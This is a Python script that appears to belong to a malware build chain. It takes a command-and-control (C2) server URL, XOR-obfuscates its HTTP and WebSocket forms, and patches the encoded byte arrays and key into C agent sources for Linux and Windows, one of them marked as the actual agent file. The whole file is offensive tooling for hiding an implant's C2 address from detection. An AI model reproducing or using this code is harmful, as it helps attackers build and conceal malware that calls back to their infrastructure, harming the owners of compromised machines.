#!/usr/bin/env python3
import sys
import random

def xor_encrypt(data, key):
    return bytes([b ^ key for b in data.encode()])

def has_null_bytes(encrypted):
    """Check if encrypted data contains null bytes (excluding terminator)"""
    return 0x00 in encrypted[:-1] if len(encrypted) > 1 else False

def generate_safe_key(url):
    """Generate a key that doesn't produce null bytes in encrypted output"""
    for attempt in range(1000):
        key = random.randint(1, 255)
        encrypted = xor_encrypt(url, key)
        if not has_null_bytes(encrypted):
            return key, encrypted
    raise Exception(f"Could not find safe XOR key for {url} after 1000 attempts")

if len(sys.argv) < 2:
    print("Usage: python xor_gen.py <C2_HTTP_URL>")
    sys.exit(1)

http_url = sys.argv[1]
ws_url = http_url.replace("https://", "wss://").replace("http://", "ws://")

print(f"[*] Obfuscating URLs:")
print(f"    HTTP: {http_url}")
print(f"    WS:   {ws_url}")

# Generate safe key
key, http_enc = generate_safe_key(http_url)
# Use same key for WS URL
ws_enc = xor_encrypt(ws_url, key)

# Verify no null bytes in WS either
if has_null_bytes(ws_enc):
    print("[!] Warning: WS URL has null bytes, regenerating...")
    key, http_enc = generate_safe_key(http_url)
    ws_enc = xor_encrypt(ws_url, key)
    if has_null_bytes(ws_enc):
        print("[!] Error: Cannot find key that works for both URLs")
        sys.exit(1)

# Format as C array with null terminator
def format_c_array(data):
    hex_bytes = ', '.join(f'0x{b:02X}' for b in data)
    return f"{{ {hex_bytes}, 0x00 }}"

http_array = format_c_array(http_enc)
ws_array = format_c_array(ws_enc)

# Update obsf_agent_linux.c
with open("obsf_agent_linux.c", "r") as f:
    content = f.read()

# Replace the arrays
import re
content = re.sub(
    r'unsigned char HTTP_URL_ENC\[\] = \{[^}]+\};',
    f'unsigned char HTTP_URL_ENC[] = {http_array};',
    content
)
content = re.sub(
    r'unsigned char WS_URL_ENC\[\] = \{[^}]+\};',
    f'unsigned char WS_URL_ENC[] = {ws_array};',
    content
)
content = re.sub(
    r'unsigned char KEY = 0x[0-9A-Fa-f]+;',
    f'unsigned char KEY = 0x{key:02X};',
    content
)

with open("obsf_agent_linux.c", "w") as f:
    f.write(content)

print("[+] Updated obsf_agent_linux.c")

# Update obsf_agent_windows.c if it exists
try:
    with open("obsf_agent_windows.c", "r") as f:
        content = f.read()

    # Replace the arrays
    content = re.sub(
        r'unsigned char HTTP_URL_ENC\[\] = \{[^}]+\};',
        f'unsigned char HTTP_URL_ENC[] = {http_array};',
        content
    )
    content = re.sub(
        r'unsigned char WS_URL_ENC\[\] = \{[^}]+\};',
        f'unsigned char WS_URL_ENC[] = {ws_array};',
        content
    )
    content = re.sub(
        r'unsigned char KEY = 0x[0-9A-Fa-f]+;',
        f'unsigned char KEY = 0x{key:02X};',
        content
    )

    with open("obsf_agent_windows.c", "w") as f:
        f.write(content)
    print("[+] Updated obsf_agent_windows.c")
except FileNotFoundError:
    print("[!] obsf_agent_windows.c not found, skipping")

# Update super_obsf_agent.c (ACTUAL AGENT FILE)
try:
    with open("super_obsf_agent.c", "r") as f:
        content = f.read()

    # Replace the arrays
    content = re.sub(
        r'unsigned char HTTP_URL_ENC\[\] = \{[^}]+\};',
        f'unsigned char HTTP_URL_ENC[] = {http_array};',
        content
    )
    content = re.sub(
        r'unsigned char WS_URL_ENC\[\] = \{[^}]+\};',
        f'unsigned char WS_URL_ENC[] = {ws_array};',
        content
    )
    content = re.sub(
        r'unsigned char KEY = 0x[0-9A-Fa-f]+;',
        f'unsigned char KEY = 0x{key:02X};',
        content
    )

    with open("super_obsf_agent.c", "w") as f:
        f.write(content)
    print("[+] Updated super_obsf_agent.c (TARGET)")
except FileNotFoundError:
    print("[!] super_obsf_agent.c not found!")

print(f"[+] Using XOR key: 0x{key:02X}")
